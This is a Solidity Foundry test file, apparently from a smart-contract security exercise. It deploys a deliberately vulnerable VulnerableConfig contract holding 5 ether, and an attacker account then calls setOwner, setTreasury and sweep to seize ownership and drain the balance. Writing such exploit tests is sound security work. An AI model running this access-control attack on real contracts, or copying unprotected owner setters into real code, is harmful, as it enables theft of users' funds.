// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import { EtherShieldTest } from "./helpers/EtherShieldTest.sol";
import { VulnerableConfig } from "../src/vulnerable/VulnerableConfig.sol";

contract ConfigTest is EtherShieldTest {
    uint256 internal constant FUNDS = 5 ether;

    function test_Exploit_AnyoneTakesOwnershipAndFunds() public {
        vm.prank(owner);
        VulnerableConfig config = new VulnerableConfig{ value: FUNDS }();

        vm.startPrank(attacker);
        config.setOwner(attacker);
        config.setTreasury(attacker);
        config.sweep();
        vm.stopPrank();

        assertEq(config.owner(), attacker);
        assertEq(attacker.balance, INITIAL_BALANCE + FUNDS);
        assertEq(address(config).balance, 0);
    }
}
